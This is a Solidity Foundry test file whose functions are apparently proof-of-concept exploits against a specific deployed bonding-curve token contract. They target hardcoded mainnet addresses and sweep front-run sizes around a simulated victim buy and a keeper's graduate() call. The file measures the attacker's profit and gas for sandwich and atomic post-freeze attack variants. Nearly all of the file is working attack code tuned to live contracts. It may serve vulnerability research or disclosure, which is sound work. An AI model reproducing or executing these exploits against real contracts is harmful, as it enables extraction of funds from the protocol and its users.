// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;
import "forge-std/Test.sol";

interface ICurve {
    function curves(address) external view returns (uint112 realEth, uint112 tokenReserve, uint8 status, bool buysPaused, uint16 paramsId);
    function graduate(address token) external;
    function buy(address token, uint256 minTokensOut) external payable returns (uint256);
    function sell(address token, uint256 tokensIn, uint256 minEthOut) external returns (uint256);
    function pokePriceCheckpoint() external;
    function twapRef() external view returns (bool,uint256,uint32);
}
interface IWETH {
    function deposit() external payable;
    function withdraw(uint256) external;
    function approve(address,uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}
interface IFeeRouter {
    function swapExactTokensForTokens(uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline) external returns (uint256[] memory amounts);
}
interface IERC20 { function approve(address,uint256) external returns(bool); function balanceOf(address) external view returns(uint256); }

contract MotoLiveFreshTest is Test {
    ICurve constant CURVE = ICurve(0xb65b67e986d7B097652920d72202F2c78319BC2C);
    IFeeRouter constant FEE = IFeeRouter(0x9f846ef584FD44d075B5E8dF00dDB4416da61a80);
    IWETH constant WETH = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    address constant MOTO = 0xBd965230588EAA536dE6aA45E8ebbc01638535e0;
    address constant TOKEN = 0x95F9203951D06abaB5EeEc516A8F526295Bc86Fe;
    address constant VICTIM = address(0xCAFE01);
    address constant KEEPER = address(0xBEEF02);
    receive() external payable {}

    function _swap(address a, address b, uint256 amt) internal returns (uint256 out) {
        IERC20(a).approve(address(FEE), type(uint256).max);
        address[] memory path = new address[](2); path[0]=a; path[1]=b;
        uint256 before = IERC20(b).balanceOf(address(this));
        FEE.swapExactTokensForTokens(amt, 0, path, address(this), block.timestamp);
        out = IERC20(b).balanceOf(address(this)) - before;
    }

    function _warm() internal {
        (bool ok,,)=CURVE.twapRef();
        emit log_named_string("twapRef ok before", ok?"yes":"no");
        CURVE.pokePriceCheckpoint();
        vm.warp(block.timestamp + 181);
        CURVE.pokePriceCheckpoint();
        vm.warp(block.timestamp + 12);
        (ok,,)=CURVE.twapRef();
        emit log_named_string("twapRef ok after", ok?"yes":"no");
    }

    function test_poc_current_sandwich_sweep() public {
        vm.deal(address(this), 100 ether); vm.deal(VICTIM, 100 ether);
        _warm();
        uint256[9] memory xs = [uint256(0.005 ether), 0.01 ether, 0.02 ether, 0.025 ether, 0.03 ether, 0.035 ether, 0.04 ether, 0.05 ether, 0.08 ether];
        for (uint i; i<xs.length; i++) {
            uint256 snap = vm.snapshot();
            uint256 start = address(this).balance + WETH.balanceOf(address(this));
            WETH.deposit{value: xs[i]}();
            _swap(address(WETH), MOTO, xs[i]);
            uint256 motoBal = IERC20(MOTO).balanceOf(address(this));
            vm.prank(VICTIM);
            bool buyOk;
            try CURVE.buy{value: 6 ether}(TOKEN, 0) { buyOk = true; } catch { buyOk = false; }
            bool gradOk;
            vm.prank(KEEPER);
            try CURVE.graduate(TOKEN) { gradOk = true; } catch { gradOk = false; }
            if (gradOk) {
                uint256 g = gasleft();
                _swap(MOTO, address(WETH), motoBal);
                g = g - gasleft();
                uint256 end = address(this).balance + WETH.balanceOf(address(this));
                emit log_named_uint("x_wei", xs[i]);
                emit log_named_string("buyOk", buyOk?"yes":"no");
                emit log_named_string("gradOk", gradOk?"yes":"no");
                emit log_named_int("pnl_wei", int256(end)-int256(start));
                emit log_named_uint("backgas", g);
            } else {
                emit log_named_uint("x_wei", xs[i]);
                emit log_named_string("buyOk", buyOk?"yes":"no");
                emit log_named_string("gradOk", "no");
                emit log_named_int("pnl_wei", 0);
            }
            vm.revertTo(snap);
        }
    }

    function _forced(address token, uint256 frontEth, uint256 wethFrac) internal returns (int256 pnlWei, bool gradOk) {
        uint256 start = address(this).balance + WETH.balanceOf(address(this));
        uint256 tBefore = IERC20(token).balanceOf(address(this));
        (bool bok,) = address(CURVE).call{value: 6 ether}(abi.encodeWithSignature("buy(address,uint256)", token, uint256(0)));
        if (!bok) return (0,false);
        uint256 tokensGot = IERC20(token).balanceOf(address(this)) - tBefore;
        if (frontEth > 0) {
            WETH.deposit{value: frontEth}();
            _swap(address(WETH), MOTO, frontEth);
        }
        try CURVE.graduate(token) { gradOk = true; } catch { gradOk = false; }
        if (!gradOk) return (0,false);
        uint256 motoBal = IERC20(MOTO).balanceOf(address(this));
        if (motoBal > 0) _swap(MOTO, address(WETH), motoBal);
        uint256 wpart = tokensGot * wethFrac / 100;
        if (wpart > 0) _swap(token, address(WETH), wpart);
        if (tokensGot > wpart) {
            _swap(token, MOTO, tokensGot - wpart);
            uint256 m2 = IERC20(MOTO).balanceOf(address(this));
            if (m2>0) _swap(MOTO, address(WETH), m2);
        }
        uint256 end = address(this).balance + WETH.balanceOf(address(this));
        pnlWei = int256(end) - int256(start);
    }

    function test_poc_forced_attack_sweep() public {
        vm.deal(address(this), 1000 ether);
        _warm();
        address[3] memory toks = [address(0x95F9203951D06abaB5EeEc516A8F526295Bc86Fe), address(0x247950858729C6E57c79187c0e39b41133F743d2), address(0xc716bc9D4607345F7ba492C763C92F66Ed3ae274)];
        uint256[6] memory fronts = [uint256(0), 0.01 ether, 0.03 ether, 0.05 ether, 0.1 ether, 0.2 ether];
        uint256[3] memory fracs = [uint256(0), 50, 100];
        for (uint ti; ti<toks.length; ti++) {
            (uint112 re, uint112 tr, uint8 st,,) = CURVE.curves(toks[ti]);
            emit log_named_address("token", toks[ti]);
            emit log_named_uint("start_realEth", re); emit log_named_uint("start_tokenReserve", tr); emit log_named_uint("start_status", st);
            for (uint fi; fi<fronts.length; fi++) {
                for (uint wi; wi<fracs.length; wi++) {
                    uint256 snap = vm.snapshot();
                    (int256 pnl, bool ok) = _forced(toks[ti], fronts[fi], fracs[wi]);
                    emit log_named_uint("front_wei", fronts[fi]);
                    emit log_named_uint("wethFrac", fracs[wi]);
                    emit log_named_string("gradOk", ok?"yes":"no");
                    emit log_named_int("pnl_wei", pnl);
                    vm.revertTo(snap);
                }
            }
        }
    }

    function test_poc_current_sandwich_boundary() public {
        vm.deal(address(this), 100 ether); vm.deal(VICTIM, 100 ether);
        _warm();
        uint256[11] memory xs = [uint256(0.05 ether), 0.055 ether, 0.06 ether, 0.065 ether, 0.07 ether, 0.072 ether, 0.074 ether, 0.075 ether, 0.076 ether, 0.078 ether, 0.08 ether];
        for (uint i; i<xs.length; i++) {
            uint256 snap = vm.snapshot();
            uint256 start = address(this).balance + WETH.balanceOf(address(this));
            WETH.deposit{value: xs[i]}();
            _swap(address(WETH), MOTO, xs[i]);
            uint256 motoBal = IERC20(MOTO).balanceOf(address(this));
            vm.prank(VICTIM);
            bool buyOk;
            try CURVE.buy{value: 6 ether}(TOKEN, 0) { buyOk = true; } catch { buyOk = false; }
            bool gradOk;
            vm.prank(KEEPER);
            try CURVE.graduate(TOKEN) { gradOk = true; } catch { gradOk = false; }
            int256 pnl;
            if (gradOk) {
                _swap(MOTO, address(WETH), motoBal);
                uint256 end = address(this).balance + WETH.balanceOf(address(this));
                pnl = int256(end)-int256(start);
            }
            emit log_named_uint("x_wei", xs[i]);
            emit log_named_string("gradOk", gradOk?"yes":"no");
            emit log_named_int("pnl_wei", pnl);
            vm.revertTo(snap);
        }
    }

    function test_poc_postfreeze_atomic() public {
        vm.deal(address(this), 100 ether); vm.deal(VICTIM, 100 ether);
        _warm();
        // Simulate victim floor-hitting buy (the gate), as a separate actor/transaction.
        vm.prank(VICTIM);
        CURVE.buy{value: 6 ether}(TOKEN, 0);
        (uint112 re, uint112 tr, uint8 st,,) = CURVE.curves(TOKEN);
        emit log_named_uint("frozen_realEth", re); emit log_named_uint("frozen_tokenReserve", tr); emit log_named_uint("frozen_status", st);
        uint256 start = address(this).balance + WETH.balanceOf(address(this));
        WETH.deposit{value: 0.05 ether}();
        _swap(address(WETH), MOTO, 0.05 ether);
        uint256 motoBal = IERC20(MOTO).balanceOf(address(this));
        CURVE.graduate(TOKEN);
        _swap(MOTO, address(WETH), motoBal);
        uint256 end = address(this).balance + WETH.balanceOf(address(this));
        emit log_named_int("postfreeze_atomic_pnl_wei", int256(end)-int256(start));
        (uint112 re2, uint112 tr2, uint8 st2,,) = CURVE.curves(TOKEN);
        emit log_named_uint("after_status", st2);
    }

    function test_poc_boundary_fine() public {
        vm.deal(address(this), 100 ether); vm.deal(VICTIM, 100 ether);
        _warm();
        uint256[9] memory xs = [uint256(0.0522 ether), 0.0525 ether, 0.0528 ether, 0.053 ether, 0.0531 ether, 0.0532 ether, 0.0533 ether, 0.0535 ether, 0.0538 ether];
        for (uint i; i<xs.length; i++) {
            uint256 snap = vm.snapshot();
            uint256 start = address(this).balance + WETH.balanceOf(address(this));
            WETH.deposit{value: xs[i]}();
            _swap(address(WETH), MOTO, xs[i]);
            uint256 motoBal = IERC20(MOTO).balanceOf(address(this));
            vm.prank(VICTIM);
            CURVE.buy{value: 6 ether}(TOKEN, 0);
            bool gradOk;
            vm.prank(KEEPER);
            try CURVE.graduate(TOKEN) { gradOk = true; } catch { gradOk = false; }
            int256 pnl;
            if (gradOk) { _swap(MOTO, address(WETH), motoBal); uint256 end = address(this).balance + WETH.balanceOf(address(this)); pnl = int256(end)-int256(start); }
            emit log_named_uint("x_wei", xs[i]); emit log_named_string("gradOk", gradOk?"yes":"no"); emit log_named_int("pnl_wei", pnl);
            vm.revertTo(snap);
        }
    }

    function test_gas_postfreeze_atomic_0522() public {
        vm.deal(address(this), 100 ether); vm.deal(VICTIM, 100 ether);
        _warm();
        vm.prank(VICTIM);
        CURVE.buy{value: 6 ether}(TOKEN, 0);
        uint256 start = address(this).balance + WETH.balanceOf(address(this));
        uint256 g0 = gasleft();
        WETH.deposit{value: 0.0522 ether}();
        _swap(address(WETH), MOTO, 0.0522 ether);
        uint256 motoBal = IERC20(MOTO).balanceOf(address(this));
        CURVE.graduate(TOKEN);
        _swap(MOTO, address(WETH), motoBal);
        uint256 g1 = gasleft();
        uint256 end = address(this).balance + WETH.balanceOf(address(this));
        emit log_named_int("atomic_pnl_wei", int256(end)-int256(start));
        emit log_named_uint("atomic_gas_used", g0-g1);
    }
}
